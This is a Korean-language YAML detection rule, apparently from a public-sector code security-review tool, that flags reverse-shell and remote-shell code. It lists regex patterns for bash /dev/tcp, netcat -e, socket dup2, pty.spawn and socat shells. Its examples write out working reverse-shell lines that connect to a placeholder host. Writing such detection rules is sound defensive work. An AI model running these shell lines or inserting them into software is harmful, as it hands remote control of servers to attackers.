---
id: GOV-REVERSE-SHELL-001
title_ko: 리버스 셸·원격 셸 연결 코드
title_en: Reverse shell or remote shell connection
status: approved
source_layer: baseline
sources:
  - publisher: 기관 보안성검토 결과
    document: AI활용 프로그램 개발 보안성검토 결과
    item: 악성기능 삽입 금지 · 비인가 외부 통신 금지(원격제어)
cwe: [CWE-506, CWE-78]
severity: critical
decision_default: block
domains: [hidden-code]
languages: [python, javascript, typescript, shell, powershell, data, config]
scenarios: [web-app, data-pipeline, batch-job, llm-integration, agent]
related_baseline: [GOV-AGENT-C2-CHANNEL-001]
verified_at: 2026-12-10
review_due: 2027-06-10
detection:
  patterns:
    # bash /dev/tcp 리버스 셸
    - '/dev/tcp/[A-Za-z0-9.\-]+/\d{1,5}'
    # netcat 으로 셸 넘기기
    - '\bn(?:c|cat|etcat)(?:\.exe)?\b[^\n]{0,80}\s-(?:e|c)\s+[''\"]?/?(?:usr/)?(?:bin/)?(?:ba|z|da)?sh\b'
    # 소켓을 표준 입출력에 붙임(Python 리버스 셸 전형)
    - '\bos\.dup2\s*\(\s*\w+(?:\.\w+)*\.fileno\s*\(\s*\)\s*,\s*[012]\s*\)'
    # pty 로 셸 띄우기
    - '\bpty\.spawn\s*\(\s*[''\"]/bin/(?:ba|z)?sh[''\"]'
    # socat 셸 실행
    - '\bsocat\b[^\n]{0,120}\bexec:[''\"]?(?:/bin/)?(?:ba|z)?sh'
  # 구문 자체가 증거다(입력 출처와 무관) — '패턴 일치만이면 차단하지 않는다' 근거 정책의 대상이 아니다.
  confidence: confirmed
  category: hidden-code
  why_it_matters: >-
    리버스 셸은 서버가 외부 공격자에게 먼저 연결해 셸을 넘겨주는 원격제어 통로입니다. 보안성검토 결과는 백도어·비인가 원격접속 기능을 금지합니다.
  public_sector_impact:
    - 서버 원격 장악
    - 내부망 침투 발판
  safe_fix: |
    이 코드를 제거하고 출처를 확인하세요. 의도하지 않은 코드라면 침해 사고로 보고 보안담당자에게 즉시 알리세요.
  references:
    - CWE-506
    - MITRE ATT&CK T1059
  can_auto_fix: false
examples:
  language: python
  positive:
    - 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'
    - 'os.dup2(s.fileno(), 0)'
    - 'pty.spawn(''/bin/bash'')'
    - 'nc 203.0.113.7 4444 -e /bin/sh'
  negative:
    - 'os.dup2(devnull.fileno(), 3)'
    - 'subprocess.run([''/bin/sh'', ''-c'', ''ls''])'
    - 'nc -z db.internal 5432'
---

# 리버스 셸·원격 셸 연결 코드

bash /dev/tcp, netcat -e 셸, 소켓 fileno 를 표준 입출력(0·1·2)에 dup2, pty.spawn 셸, socat exec 셸을 찾는다.
